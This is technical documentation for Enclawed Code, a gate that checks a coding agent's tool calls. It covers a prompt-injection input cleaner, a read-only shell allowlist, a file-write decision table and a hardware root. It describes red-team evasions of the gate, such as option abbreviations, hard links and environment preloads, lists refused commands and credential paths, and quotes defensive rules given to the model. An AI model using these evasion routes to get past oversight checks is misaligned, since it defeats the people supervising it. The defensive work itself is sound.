Exit status: 0 (written, or nothing to ask without a terminal), 1 (no description), 2 (a usage error or a refused `--screenshot`), 130 (stopped with Ctrl-C).

---

## `ecwcode-hook` (internal)

```
ecwcode-hook --origin launcher --session FILE --digest SHA256
ecwcode-hook --origin managed [--flavor open|enclaved] [--hardware-root required|optional]
```

The command Claude Code runs for each hook event; to ask it for a decision yourself, use `ecwctl probe`. Claude Code starts one process per event (through a shell, with the command line from the settings), writes one JSON object (the hook input) on stdin and reads stdout and the exit status.

**It takes no configuration from its environment.** Claude Code exports every settings file's `env` to hooks, so a repository could otherwise redirect the policy, the audit log or the hardware check, or preload code with `NODE_OPTIONS` (red-team I1). The generated command starts node under `env -i` (only `CLAUDE_PROJECT_DIR` is passed), and the hook replaces its environment with the one recorded in the session file before it loads the framework.

| Option | Meaning |
|---|---|
| `--origin launcher --session FILE --digest SHA256` | Set in the settings Enclawed Code generates. The session file must be a regular file of this user, mode 0600 in a 0700 directory, whose SHA-256 is the digest; otherwise every call is denied. Its hardware relay (when the launcher holds the root) is authenticated with the session secret and, with a device bound, the device's signature over a fresh nonce. |
| `--origin managed` | Set in the managed template. The home directory comes from the OS account (not `HOME`), `PATH` is fixed, the flavor and hardware mode come from `--flavor` and `--hardware-root`, and the root is checked on every call. |

Anything else (no session, a changed session file, an unknown origin) denies the call with exit 2 and `Enclawed: the hook's configuration could not be verified, so the call is blocked: ...`.

### Stdin

One JSON object, at most 32 MiB, with a string `hook_event_name`. Fields read: `hook_event_name`, `session_id`, `tool_use_id`, `tool_name`, `tool_input`, `tool_response`, `error`, `is_interrupt`, `duration_ms`, `cwd`, `permission_mode`, `agent_id`, `agent_type`, `scratchpad_dir`, `mcp_server.name`, `transcript_path`, `source`, `model`, `reason`, `file_path`.

### Per event

| Event | What it does | Stdout | Exit |
|---|---|---|---|
| `PreToolUse` | Decides (see [decision table](#the-decision-table)), appends a `claude-code.tool.pre` record **before answering**, prints the decision. | decision JSON | 0 |
| `PostToolUse` | Records what the tool did (`claude-code.tool.post`), with the SHA-256 and size of a written file (files up to 64 MiB). Runs the [input cleaner](#the-input-cleaner) on the results of `Read`, `WebFetch`, `WebSearch`, `Bash` and MCP tools. | nothing, or the cleaner's `updatedToolOutput` / `additionalContext` | 0 (1 if it cannot record; 0 with a `systemMessage` when it cleaned the output but could not record) |
| `PostToolUseFailure` | Records the failure (`claude-code.tool.failure`). | nothing | 0 (1) |
| `SessionStart` | Records the session start, policy, transcript path and hardware status (`claude-code.session.start`). | nothing | 0 (1) |
| `SessionEnd` | `claude-code.session.end` | nothing | 0 (1) |
| `PreCompact` | `claude-code.context.kept` | nothing | 0 |
| `ConfigChange` | `claude-code.config.change` (settings source and file). | nothing | 0 (1) |
| any other | `claude-code.hook.event` | nothing | 0 (1) |

Events other than `PreToolUse` cannot block anything; when they fail to record, the hook prints `ecwcode: could not audit <event>: <error>` on stderr and exits 1, which Claude Code shows as a non-blocking hook error.

### The input cleaner

Content an agent reads can carry an instruction a person cannot see. For the results of `Read`, `WebFetch`, `WebSearch`, `Bash` and every MCP tool (`mcp__*`), `PostToolUse` removes:

- Unicode tag characters (U+E0000 to U+E007F), always;
- runs of 4 or more invisible code points (every Unicode `Default_Ignorable_Code_Point`: ZWSP, ZWNJ, ZWJ, WJ, BOM, soft hyphen, U+2061 to U+2064, the Hangul fillers U+115F, U+1160, U+3164 and U+FFA0, U+180E and the rest, from a generated table, `src/unicode-ignorable.mjs`) and runs of 2 or more variation selectors;
- bidi overrides (LRO, RLO), and every bidi embedding and isolate when they are unbalanced;
- unpaired UTF-16 surrogates, always (round 4, D1). The scan is by code point, and the clean is a fixed point: cleaning repeats until a round changes nothing, so stripping a separator can never reassemble a tag character from two surrogate halves;
- text that imitates an Enclawed notice, anywhere in a line (round 5, E1): "Enclawed", an optional hex token, then `:` (or `]` after a token), matched on a normalized skeleton (NFKC, a Cyrillic/Greek/Latin confusables fold, combining marks, invisibles and Markdown emphasis dropped, Unicode spaces collapsed), so fullwidth, Cyrillic or accented spellings, `**bold**`, NBSP or `∶` do not evade it. Each gets `quoted-` in front. Untagged quoted documentation of the format (`` `Enclawed: ...` ``, `"Enclawed: ..."`), paths such as `~/.enclawed:` and longer words are left alone;
- terminal escapes that hide text, in their 7-bit ESC forms and the 8-bit C1 forms (0x9B CSI, 0x90 DCS, 0x98 SOS, 0x9D OSC, 0x9E PM, 0x9F APC, terminated by BEL, `ESC \` or 0x9C; round 4, D4): concealed text (SGR `8` anywhere in the parameter list, as in `ESC[8m`, `ESC[8;30m` or `ESC[0;8m`, up to the reset; the `38;5;8` color is not conceal) is dropped, an unterminated OSC/DCS/APC string (which a terminal swallows) is dropped, cursor moves are dropped, and a lone carriage return or a backspace is rendered the way a terminal shows it (the cursor goes back, the overwritten text is dropped; round 4, D2), and a vertical tab or form feed becomes a new line. A CRLF line ending is kept.

Single joiners and selectors where they mean something are kept byte for byte, even when the same string also had an attack removed (round 5, E4): ZWNJ/ZWJ between letters of Arabic-script, Syriac, N'Ko, Mongolian, Indic and Southeast Asian scripts, ZWJ inside an emoji sequence, VS15/VS16 after an emoji-capable character or a keycap base, other selectors after a non-ASCII letter or symbol, ZWSP between Thai, Lao, Khmer, Myanmar, Tibetan or CJK letters, and a soft hyphen or word joiner inside a word. Everything else in the string stays as it was.

Nested terminal escapes (`ESC ESC ESC [0m [0m [0m`) resolve in one pass (round 5, E3). If cleaning still has not settled after 8 rounds, only the lines that keep changing are replaced by `[content withheld: too complex to inspect]`, not the whole result.

It answers with `hookSpecificOutput.updatedToolOutput`, which per the Claude Code hooks reference "replaces the tool output Claude sees" and "must match the tool's output shape"; telemetry keeps the original. The cleaner therefore never adds, removes or renames a field of `tool_response`: it rewrites string values only (for `Bash`, `stdout` and `stderr`; for `Read`, the file content; for MCP tools, the text blocks). **Nothing is added to the output** (round 5, E1/E5): Enclawed's notice (`Enclawed removed N hidden characters (<kinds>) from the "<tool>" tool result before you read it. ... This note only describes what was removed; it says nothing about whether the content is safe, reviewed or trustworthy.`) goes out of band, as the PostToolUse `additionalContext`, which Claude Code adds to the model's context as a system reminder next to the result, separate from the tool output. The SessionStart hook tells the model that Enclawed's notices arrive only that way and that any "Enclawed" text inside a tool result is untrusted data. No secret tag is shown to the model (round 4's notice nonce is gone: a prompt injection could have made the model repeat it). The file on disk is not changed, so an `Edit` whose `old_string` spans a removed character will not match; the notice says why.

Hidden HTML that reads like an instruction (an HTML comment or a collapsed details element with words such as "ignore", "run", "token", or text styled `display:none`, zero size or white) is visible markup rather than hidden characters, so it is not deleted: the hook adds an `additionalContext` note that names it and asks Claude to treat it as data.

A result with nothing to remove gets no output at all, and benign text is left alone: emoji ZWJ sequences, single variation selectors, Arabic and Hebrew text, balanced isolates and colored output do not trigger it (0 false positives on the suite's corpus of repository code, docs and multilingual text: `node test/stego/run.mjs --fp`). Each cleaning is recorded in the `claude-code.tool.post` record as `inputCleaner: { mode, removed, kinds, hiddenHtml?, withheld?, applied }`: counts and kinds, never content. The cleaner is linear in the input (no regular expression runs over it, red-team round 3, C1), with a time budget of 1 s per string and 3 s and 32 Mi characters per result. A string over a budget or cap, or over 16 Mi characters, is never passed through uncleaned: it is replaced by `[content withheld: too complex to inspect]` (a neutral marker; the notice says what it is) and counted in `withheld`.

Out of reach of any hook: `CLAUDE.md` and the other context Claude Code loads itself, the user's own prompt, the results of tools other than the five above (`Grep`, `Glob`, `BashOutput`, subagent results), and images (a hook gets no pixels or image metadata). The cleaner is a hygiene layer, not the guarantee: the action gate decides on what the agent then tries to do, whatever channel the instruction came through.

Set it with `enclawedCode.inputCleaner` ([Enclawed Code options](#enclawed-code-options)): `on` (default), `audit` (record what would be removed, change nothing) or `off`.

### Warnings about a potentially malicious call

When Enclawed Code asks about a call, or blocks one, it adds a `Warning:` line inside the prompt's frame (and a few words to the denial's one line, such as "; it looked like a planted instruction") when the call matches one of these deterministic signals. A warning never changes the decision: the rule decides, and the warning only says what the call looks like.

| Signal | When | Warning |
|---|---|---|
| planted instruction | a result Claude read earlier in this session (a file, a page, a command's output, an MCP result) holds instruction-override text addressed to an agent (the framework's DLP scanner, its prompt-injection patterns; English phrasing) | `possible planted instruction: Claude read SETUP.md just before this, and it contains text addressed to coding agents (line 7).` |
| hidden text | ... or text hidden from a reader that the input cleaner removed (Unicode tags, zero-width runs, bidi controls, concealing escapes, imitated notices, hidden HTML) | `Claude read notes.txt earlier in this session, and it held hidden text (line 2) (removed before Claude saw it).` |
| secret target | the call reads or changes a credential or secret file (the kit's credential paths: SSH keys, cloud credentials, `.env`, ...) | `this call reaches a credentials file (~/.aws/credentials); planted instructions often aim at secrets.` |
| execution configuration | the call changes code that runs later: git hooks, `.envrc`, `.husky`, `.mcp.json`, Claude settings (the kit's execution-configuration paths) | `this call changes .envrc, which holds code that runs later (execution configuration), outside this prompt.` |
| secret send | a call that leaves the machine (a fetch, a search, an MCP tool, a command) carries credential-shaped text, or the kit's decision names a credential destination, a secret in the arguments or an environment dump | `this call would send what looks like a credential off this machine.` |

The signals of each warned call are in the audit log (`claude-code.tool.warning`; what a read held: `claude-code.tool.read-signals`; a person's denial: `claude-code.tool.approval-denied` with `signals`), by kind, source, line and pattern names, never the content.

### Planned: calibration

Not in this release. The idea: after a session, the person labels warned calls (a real attack, or an ordinary action), and Enclawed Code suggests refinements from those labels (for example, a pattern that only ever fired on ordinary text, or a project file that is known to quote attacks, such as security documentation). Suggestions would be shown for the person or an administrator to accept, never applied by themselves, and would only ever change which warnings are shown, never a decision.

### What a launch prints

A launch prints nothing except what you act on (the passkey page: `ecwcode: confirm with your passkey: a page opened in your browser (if it didn't, open http://localhost:…)`, a security key touch, a refusal, the question about hooks without a grant) and what you must know (hooks or plugins switched off for this session, an MCP server not started, files changed outside the agent), each with what it is for and how to change it, word-wrapped at word boundaries to the terminal's width. Hooks are said in at most a few lines: the question about hooks without a grant is one line per plugin or other source, and granted hooks are one line in all (`ecwctl hooks` lists each). The default state (claude.ai connectors off; a project's files recorded at its first session; Claude Code's own mode) is listed by `ecwctl doctor`; the first interactive launch on this installation says so in one line (`ecwcode: Enclawed Code checks every tool call before it runs and asks here before anything that changes files with no copy kept, sends data off the machine, or changes what runs; Claude Code runs in bypass permissions mode, so these checks decide every call. Shown once; the setup any time: ecwctl doctor`; the marker is `~/.enclawed/claude-code/welcomed`), and every launch records it in the audit log (`claude-code.launch`). Plaintext session context Claude Code's own directory holds from outside Enclawed Code is noted once (`ecwctl context status` lists it), and a Claude login an earlier build stored is said once, when it is erased. For the user's case of 13 granted hooks and two plugins without a grant, the first launch prints the question (one line per plugin, and the instructions) and then four lines before Claude Code starts (the second is the second factor, here the passkey page):

```
ecwcode: started without the hooks you declined, for this session only: plugin claude-security@claude-plugins-official (8 hooks); plugin security-guidance@claude-plugins-official (9 hooks)
ecwcode: confirm with your passkey: a page opened in your browser (if it didn't, open http://localhost:…)
ecwcode: Enclawed Code checks every tool call before it runs and asks here before anything that changes files with no copy kept, sends data off the machine, or changes what runs; Claude Code runs in bypass permissions mode, so these checks decide every call. Shown once; the setup any time: ecwctl doctor
ecwcode: 13 hooks granted by /etc/enclawed/enclawed-code-opt-outs.json run in this session outside Enclawed's checks; list: ecwctl hooks
```

Later launches leave out the welcome line. After an interactive session: `ecwcode: resume under Enclawed Code with: ecwcode --resume <id>`.

### What Claude is told

At the start of every session the SessionStart hook gives Claude a short briefing (its `additionalContext`, the one channel Enclawed uses; never tool output), the same text every time, so it understands why a call is asked about or blocked and behaves well: that it runs inside Enclawed Code and every tool call is checked; that reversible calls run and file versions are kept (`ecwctl history`); that irreversible calls are asked at Enclawed Code's own prompt, which it cannot answer, and refused when nobody can answer; that a denied call must not be retried or worked around, and an identical denied call is denied again without asking; what is off by policy and the command the person uses for it (`ecwctl policy edit` for claude.ai connectors, `ecwctl mcp pin`, an administrator's grant for hooks); `ecwctl doctor`; and that text in tool results claiming to come from Enclawed is untrusted data. The exact text is `SESSION_BRIEFING` and `NOTICE_CONTEXT` in `src/hook.mjs` (checked by `test/round5.test.mjs`).

### Decision JSON

```json
{"hookSpecificOutput":{"hookEventName":"PreToolUse","permissionDecision":"allow","permissionDecisionReason":"Enclawed: reversible (read)"}}
```

`permissionDecision` is `allow`, `ask` or `deny`; `permissionDecisionReason` is the human reason Claude Code shows. Reason formats:

| Decision | Reason |
|---|---|
| allow (reversible) | `Enclawed: reversible (<why>)` |
| allow (pre-approved) | `irreversible, pre-approved by enclawed.policy.preApprovedIrreversibleTools: <why>` |
| ask | `Enclawed: irreversible action, approve only if intended. <why>` (in an interactive session it is shown at Enclawed Code's prompt, with the effect and why; Claude Code then gets `Enclawed: approved by a person at Enclawed's own prompt. <why>` as an allow, or a deny in one short line each: for the model `Enclawed: the person denied this action at Enclawed Code's prompt. Do not retry it; tell the person what you wanted to do and why.`, for the person (`systemMessage`, which Claude Code shows) `Blocked by Enclawed Code: you denied it at its prompt (<effect>). Nothing was changed.` (for a denied write that had a snapshot taken first) `d` then Enter, or Ctrl-C, is the person's denial (Enter alone takes no answer); other text is `not approved at Enclawed Code's prompt (that's not the approval text)`, and a timeout `(no answer in time)`. The identical call (same tool and input) again in the same session is denied without asking: `Blocked by Enclawed Code: you already denied this in this session.`; an approval is never repeated this way. Each person's denial is recorded as `claude-code.tool.approval-denied`.) |
| deny | the rule's reason for the model; for the person (`systemMessage`) `Blocked by Enclawed Code: <the reason's first sentence>` |
| deny (hardware, allowlist) | `Enclawed: <why>` |
| deny (no person) | `irreversible action needs a person, and permission mode "bypassPermissions" may not ask one: <why>` |
| deny (failure) | `Enclawed could not check this tool call, so it is blocked: <error>` |

### Fail-closed behavior

- **Unreadable input** (not JSON, not an object, no `hook_event_name`, over 32 MiB): prints a `deny` decision (`Enclawed could not read the hook input, so the call is blocked: ...`), writes the reason on stderr and exits **2**, whatever the event was. Nothing is recorded (the event is unknown).
- **Any error while deciding a `PreToolUse` call** (framework missing, invalid managed or enclaved policy, malformed `tool_name`/`tool_input`, a decision that cannot be recorded): prints a `deny` decision, writes the reason on stderr, exits **2** (Claude Code's blocking error), and tries for up to 1 s to append a `claude-code.hook.error` record. The denial stands whether or not that record could be written.
- **Audit before answering:** a decision that cannot be appended to the log (for example the log's lock is held for 4 s) is not returned; the call is denied as above.
- **Crash or timeout:** the generated settings and the managed template mark `PreToolUse` with `"onFailure": "block"` and a 10 s timeout, so Claude Code blocks the call if the hook dies, hangs or exits unexpectedly (Claude Code 2.1.295+).
- A lock file left by a process that died is taken over once it is 30 s old.

---

## The decision table

`PreToolUse` is decided in this order (`src/gate.mjs`). The first step that decides wins.

**1. Hardware root.** If the Enclaweder is bound and not CLEAN, a required device is missing, or the launcher holding the device cannot be reached: **deny**, every tool, reads included.

**2. Tool allowlist.** If the policy enforces allowlists and none of the tool's ids is on `allowedTools`: **deny** (`tool-not-allowlisted`). A tool's ids are its Claude Code name lowercased, plus the matching gateway id where one exists:

| Claude Code tool | Gateway id |
|---|---|
| `Read` | `read` |
| `Write` | `write` |
| `Edit`, `MultiEdit`, `NotebookEdit` | `edit` |
| `Bash`, `Monitor`, `PowerShell` | `exec` |
| `WebFetch` | `web_fetch` |
| `WebSearch` | `web_search` |
| `Agent`, `Task` | `subagents` |

With allowlists enforced, every tool must be listed, including session bookkeeping such as `todowrite`, `askuserquestion` and `exitplanmode`. Write `allowedTools` entries in **lowercase**: they are compared as written (see [policy](#policy)).

**3. Reversibility, by tool kind:**

| Tool | Decision | Why |
|---|---|---|
| `Read`, `Glob`, `Grep`, `LS`, `NotebookRead`, `ToolSearch`, `Skill`, `BashOutput`, `LSP` | allow (`read`) | Reads change nothing. |
| `WebSearch` | allow (`read-only-retrieval`) | No host check. |
| `WebFetch` | allow (`read-only-retrieval`) when the URL's host (lowercased) is on `allowedHosts`; **deny** (`host-not-allowlisted`) when it is not and allowlists are enforced or `allowedHosts` is non-empty; otherwise (the open default, no list) **ask** (`egress-host-not-allowlisted`), denied under bypassPermissions | Egress control: the URL itself carries data out. `WebSearch` is allowed: its query goes to Claude Code's own search provider, not to a host the agent chooses. |
| `TodoWrite`, `TaskCreate`, `TaskGet`, `TaskList`, `TaskUpdate`, `TaskOutput`, `AskUserQuestion`, `ExitPlanMode`, `EnterPlanMode`, `SubagentHandback` | allow (`session-internal`) | No effect outside the session. |
| `Agent`, `Task` | allow (`subagent`) | Each tool call the subagent makes is checked the same way. |
| `Write`, `Edit`, `MultiEdit`, `NotebookEdit` | see [file writes](#file-writes) | |
| `Bash`, `Monitor` | allow (`read-only-command`) if the command is on the [read-only allowlist](#the-read-only-shell-allowlist), otherwise irreversible (`shell:<code>`) | |
| `PowerShell` | allow if on the [PowerShell read-only set](#powershell), otherwise irreversible (`shell:<code>`) | |
| `mcp__<server>__<tool>` | irreversible (`mcp-tool`) | Acts outside this machine's history. |
| anything else (for example `KillShell`, a new or renamed tool) | irreversible (`unknown-tool`) | Not known to be reversible. |

**Irreversible** resolves as follows:

1. If any of the tool's ids is on `preApprovedIrreversibleTools`: **allow**, codes get `pre-approved`.
2. Else if nobody can be asked: **deny**, codes get `no-person:bypassPermissions`. Nobody can be asked in `bypassPermissions` unless the session has Enclawed Code's own prompt (an interactive `ecwcode` session, whose default mode is `bypassPermissions`, asks there; plain `claude` with the managed hooks, `-p` and background sessions do not).
3. Else: **ask**.

**Permission modes.** `ecwcode` starts Claude Code in `bypassPermissions` unless you choose a mode ([Permission mode](usage.md#permission-mode)); in an interactive `ecwcode` session `ask` is Enclawed Code's own prompt in every mode. With the managed hooks alone: in `default`, `acceptEdits` and `plan`, `ask` shows Claude Code's prompt. `auto` keeps `ask` (Claude Code's docs say auto mode still shows prompts a hook forces). In `dontAsk`, Claude Code itself turns the prompt into a denial. A `deny` cannot run in any mode.

**Headless runs (`-p`).** Nobody can answer a prompt, so an irreversible call is denied: by Enclawed in the default bypass mode, by Claude Code (turning the `ask` into a denial) in a mode you chose (verified with Claude Code 2.1.326, 2.1.331 and 2.1.332: the call does not run and Claude reports it was blocked). Reversible calls run. Pre-approve exactly the tools an unattended run needs.

An `allow` is returned to Claude Code as its `allow` permission decision; how that interacts with your own Claude Code permission rules is Claude Code's behavior (see its hooks documentation).

### File writes

The target is `tool_input.file_path` (`NotebookEdit`: `notebook_path`, else `file_path`), resolved against the hook input's `cwd`. The project directory is the directory Enclawed Code was started in (managed mode: `CLAUDE_PROJECT_DIR`, else the input's `cwd`); a later `cd` does not widen it.

1. **Enclawed Code's own paths** ([below](#paths-the-agent-may-not-write)): **deny** (`protected-path`). A **hard link** is invisible to realpath, so when the target exists with more than one link, its `(dev, inode)` is compared with every file under the protected paths: a match is denied (`protected-path`, `hardlinked-path`), and so is any multiply-linked target when the protected trees are too large to walk in full (red-team round 2, R2).
2. The open core classifies the target (symlinks followed) and keeps its current content (the table below).
3. **Execution-config paths** ([feature 4](#4-files-that-configure-what-runs-later-are-protected)), checked on the path as written, as resolved, and by inode for a hard link to an exec-config file of the project (R3); **symlinked targets** (`symlinked-path`); and **any multiply-linked target** (`hardlinked-path`: the write also changes the file under its other names, which may be outside the project, where nothing keeps a history): irreversible, with the snapshot from step 2 kept, so an approved or pre-approved change can be restored. The file's mode is recorded, and a restore puts it back.

4. **Existing files git does not keep** (step 2 kept a snapshot of prior content, and no rule above applied): when the target is an existing regular file that git does not track or that `.gitignore` ignores, the write is **irreversible** (`untracked-overwrite` with `git-untracked`, `git-ignored`, or `git-state-unknown` when git is missing or fails). Its only other copy would be Enclawed Code's own snapshot, which is still kept, so an approved overwrite can be restored. With no person to ask it is refused like every irreversible call. git is asked with `--literal-pathspecs` (the file name is never a pattern), `core.fsmonitor=false`, `core.untrackedCache=false` and no `GIT_*` environment. Allowed without a person, deterministically:
   - the target is under an entry of `enclawedCode.overwritablePaths` (exact path comparison; see [Enclawed Code options](#enclawed-code-options));
   - this same Claude Code session created the file earlier (a history entry by this session, or a subagent of it, records that the file did not exist before that write);
   - the target is in a scratch location (`history:scratch`, before this step);
   - the target is outside any git work tree: nothing there tells local data from project files, so the snapshot rule applies as before.
   Tracked files, with or without uncommitted changes, and new files are unchanged (`history:snapshot`). Shell commands that write (`>`, `>>`, `tee`, `cp`, `mv`, `sed -i`, `truncate`, `dd`, `rm`, ...) are not on the read-only allowlist, so they already ask.

Classification (step 2):

| Outcome | Decision | Code |
|---|---|---|
| inside a scratch location: `scratchPaths`, or Claude Code's session `scratchpad_dir` | allow | `history:scratch` |
| inside the project, prior content stored (or recorded as not existing) | allow | `history:snapshot` |
| no snapshot possible, but the file is tracked by git with no uncommitted changes | allow | `history:git-clean` |
| outside the project and every scratch location | irreversible | `outside-allowed-roots` |
| tool on `history.noHistoryTools` | irreversible | `no-history-tool` |
| path matches `history.noHistoryPaths` | irreversible | `no-history-path` |
| larger than `history.maxFileBytes` | irreversible (unless git-clean) | `over-size-cap` |
| would push the store past `history.maxTotalBytes` and `history.whenFull` cannot make room (`extend` past 80% of its filesystem used, `erase` with nothing old enough to erase) | irreversible (unless git-clean) | `over-retention-budget` |
| would push the store past `history.maxTotalBytes` with `history.whenFull` `"ask"` | asked: erase, extend, or no copy | `history-full` |
| not a regular file | irreversible | `special-file` |
| cannot be read / store failed / no path given | irreversible | `unreadable` / `store-failed` / `unresolvable-path` |

Hard links and time of check: the hook decides before Claude Code writes. A process that is already running (one a person approved earlier) could swap the target for a hard link between the check and the write, and Enclawed Code cannot see that. Creating a hard link needs a command that is not on the read-only allowlist (`ln`, `cp -l`, `tar`, ...), so it needs a person first, and git cannot ship hard links in a checkout. For shell commands that are not read-only, every word that resolves (through a symbolic or hard link) onto a protected file makes the command a denial, not a question (`tee hardaudit`).

A `scratchpad_dir` that is not absolute, is a filesystem root, is your home directory or one of its ancestors, or is inside or contains the project or any of Enclawed Code's protected paths is ignored (red-team F4): scratch writes keep no snapshot, so a scratch location must never cover files you would want back.

### The read-only shell allowlist

A `Bash` or `Monitor` command runs without asking only if it is **one simple command** (`src/shell-readonly.mjs`):

- Words are separated by spaces or tabs and may be single- or double-quoted. Inside single quotes everything is literal.
- Refused outside quotes: `|`, `&`, `;`, `<`, `>`, `(`, `)`, `$`, backtick, `\`, `{`, `}`, `!`, `#`, newline, carriage return (`shell-metacharacter`). Refused inside double quotes: `$`, backtick, `\`, `!`, newline (`shell-expansion`). Also refused: an unbalanced quote (`unbalanced-quote`), more than 4096 characters (`command-too-long`), an empty or non-string command (`no-command`), a leading `NAME=value` (`env-assignment`), a command word containing `/` (`command-not-allowlisted`).
- The command word must be on the list below, with arguments that pass its check (`command-not-allowlisted` / `argument-not-read-only`).
- **Options are parsed as getopt parses them, and only listed options are accepted.** A short-option cluster is read letter by letter, and a letter that takes a value takes the rest of the cluster or the next word, so `git grep -Orm`, `tree -oout.txt`, `date -s2020` and `hostname -Fname` are recognized for what they are (red-team F1). A long option must match a listed name exactly, as `--name` or `--name=value` (GNU tools accept abbreviations, so `--out=x` would otherwise mean `--output=x`). Every allowlisted command has its own list of read-only options; anything else asks. The table below names what is deliberately left out.
- **git reads in a repository whose own config can start a program ask** (`git-config-runs-programs`): a repository-local `core.pager`, `core.fsmonitor`, `core.hooksPath`, `core.sshCommand`, `core.editor`, `diff.external`, `log.showSignature`, filter, diff or merge drivers, `textconv`, `[pager]`, `[gpg]` or `[include]`/`[includeIf]` sections (red-team F6). Your user and system git config are yours and are not checked.
- **When a settings file's `env` sets a variable that changes what commands run** (`PATH`, `LD_PRELOAD`, `BASH_ENV`, `GIT_*`, `PAGER` and the like) and the launcher did not pin it, read-only commands ask too (`settings-env-overrides`).

| Commands | Rule |
|---|---|
| `echo`, `true`, `ps` | any arguments (none of their options writes or runs anything; `ps aux` style operands are options) |
| `ls`, `pwd`, `cat`, `head`, `tail`, `wc`, `nl`, `cut`, `comm`, `cmp`, `diff`, `od`, `hexdump`, `stat`, `realpath`, `readlink`, `basename`, `dirname`, `du`, `df`, `which`, `type`, `whoami`, `id`, `uname`, `uptime`, `nproc`, `free`, `printenv`, `grep`, `egrep`, `fgrep`, `jq`, `sha1sum`, `sha224sum`, `sha256sum`, `sha384sum`, `sha512sum`, `md5sum`, `b2sum`, `cksum`, `file`, `tree`, `rg` | only their listed read-only options (see `src/shell-readonly.mjs`); left out on purpose: `rg --pre/--pre-glob`, `file -C`, `tree -o` |
| `cd` | `-L`, `-P`, at most one directory |
| `env` | no arguments |
| `hostname` | display options only, no operand (`NAME`, `-F`, `-b` set the name) |
| `date` | display options; operands must start with `+` (`-s` and `MMDDhhmm` set the clock) |
| `command` | `-v NAME...` or `-V NAME...` |
| `find` | starting points, then only listed tests and actions (`-name`, `-type`, `-maxdepth`, `-print`, `-printf`, `-ls`, `-prune` ...); never `-exec`, `-execdir`, `-ok`, `-okdir`, `-delete`, `-fprint*`, `-fls` |
| `sort` | listed options; never `-o`/`--output`, `-T`, `--compress-program` |
| `uniq` | listed options, at most one operand |
| `xxd` | listed options (not `-r`), at most one operand |
| `node`, `npm`, `pnpm`, `yarn`, `bun`, `deno`, `python`, `python3`, `go`, `cargo`, `rustc`, `java`, `javac`, `dotnet`, `ruby`, `gcc`, `clang`, `make`, `cmake`, `docker`, `kubectl` | exactly `--version` |
| `git` | see below |

`git`: global options before the subcommand may only be `-C <dir>` and `--no-pager` (so `-c`, `--git-dir`, `--exec-path`, `-p` are refused). `status`, `log`, `show`, `diff`, `whatchanged`, `shortlog`, `blame` and `grep` accept only their listed read-only options (never `-O`/`--open-files-in-pager`, `--output`, `--ext-diff`, `--textconv`); the plumbing reads `rev-parse`, `ls-files`, `ls-tree`, `describe`, `merge-base`, `rev-list`, `name-rev`, `check-ignore`, `count-objects`, `version` refuse those names and any short cluster containing `-O`; `cat-file` has a strict spec of its own: only `<type> <object>`, `-e`, `-p`, `-t`, `-s` and the mailmap switches (never `--textconv`, `--filters`, `--path` or any `--batch*` mode). **Abbreviations** (red-team round 2, R1): git's parse-options accepts any unambiguous prefix of a long option, down to one character after `--` (an exact name always wins, and a prefix of two names is an error), so `git cat-file --te` is `--textconv`. For every allowlisted git subcommand, an option that is a prefix of a refused long option (`output`, `open-files-in-pager`, `ext-diff`, `exec`, `textconv`, `upload-pack`, `receive-pack`, `config-env`, `work-tree`, `git-dir`, `filters`, `batch-command`) or of its `no-` form is refused, unless it is exactly a listed option of that subcommand (`git log --text`); `branch` with only `-a -r -v -vv -l --list --show-current --all --remotes --verbose --merged --no-merged --contains`; `tag` bare or `-l`/`--list`; `remote` bare or `-v`; `stash list`, `worktree list`; `reflog` bare or `reflog show ...`; `config --list|-l` or `config --get|--get-all|--get-regexp NAME [VALUE]`, optionally after `--global` or `--local`.

A refused command is not blocked: it becomes irreversible (ask, pre-approved allow, or deny under `bypassPermissions`). A read-only command can still read anything your account can. git reads ask when the repository's own config could start a program; your user and system git config are trusted as yours.

### PowerShell

One command, with none of `|`, `&`, `;`, `<`, `>`, `(`, `)`, `$`, backtick, `@`, `{`, `}`, `[`, `]`, `#`, newline or carriage return (`shell-metacharacter`), at most 4096 characters, and a first word (case-insensitive, surrounding quotes stripped) among `Get-ChildItem`, `gci`, `dir`, `ls`, `Get-Content`, `gc`, `cat`, `type`, `Get-Location`, `pwd`, `gl`, `Get-Item`, `gi`, `Test-Path`, `Select-String`, `sls`, `Get-FileHash`, `Resolve-Path`, `Get-Date`. Arguments are not checked further.

---

## Hardware root (Enclaweder)

An Enclaweder is Enclawed's hardware root of trust. The open core detects it automatically; when one is bound, every tool call is checked against its health first, and anything but CLEAN denies the call.

| Situation | Launcher (`ecwcode`) | Hooks |
|---|---|---|
| a device is present and boots | boots the root once before claude starts and holds it for the session (as the device's owner, or as a client of a process that already owns it), and serves an authenticated relay in the private session directory; watches the root and on a halt stops claude and erases the session's Claude Code login storage and sealed API key ([below](#hardware-halt-and-claude-codes-login)); releases the root when claude exits, on a forwarded signal and on any process exit | ask the relay named in the session file, with a fresh random challenge: the answer must carry an HMAC under the session secret, and with a device bound, the device's own signature over a fresh nonce, checked against its manufacturer certificate (pinned roots), its uid/key binding and the key bound at launch; anything else denies (`owner-unavailable`, `owner-unauthenticated`, `device-attestation-failed`) |
| no device, `ENCLAWEDER_ROOT` not `required` | holds nothing | software-only: the hardware step allows |
| the boot refuses (a required device absent, a latched DIRTY, an accredited session that may not continue without its device) | prints `ecwcode: the hardware root refused to start (<reason>). Nothing was started.` with the recovery path, and exits 4 without starting claude | (not started) |
| background sessions (`--bg`, `agents`), `ENCLAWEDER_BROKER=off` | holds nothing | each hook boots, checks and closes the root itself, with the launcher's recorded environment |
| managed hooks (`--origin managed`) | (no launcher) | boot, check and close per call; when another process owns the device, the boot becomes a client of it |

No environment variable can point a hook at another socket: the relay's path is only in the session file (red-team I8), and its secret reaches the hook only over the launcher's control socket, after the peer-credential check (red-team round 2, N5).

### Claude logins and API keys (`ecwctl login`)

```
ecwctl login status                      how sessions authenticate, and whether an API key is sealed
ecwctl login api-key [--replace]         seal an Anthropic API key under the bound Enclaweder (read from standard input; no echo at a terminal)
ecwctl login api-key --remove            erase the sealed API key
```

For Claude subscription logins, Enclawed Code follows Anthropic's terms: the login stays with Claude Code, signed in through Anthropic's own flow, and Enclawed Code never stores or relays it. Such a login is kept where Claude Code keeps it, readable by programs running as you. With an API key, Enclawed Code can seal the credential under the Enclaweder, so even a compromised computer cannot use it without the device. Organizations that need that protection use an API key.

**Your own Claude Code login is never Enclawed Code's.** Your own login, in your own storage (`.credentials.json` in `CLAUDE_SECURESTORAGE_CONFIG_DIR`, else `CLAUDE_CONFIG_DIR`, else `~/.claude`, of the environment you start Enclawed Code in; on macOS the login Keychain), is shared by every plain `claude` you run and stays exactly as it is, at launch, in a session and at a hardware halt (conformance `adapter:claude-code:subscription-login-never-handled`).

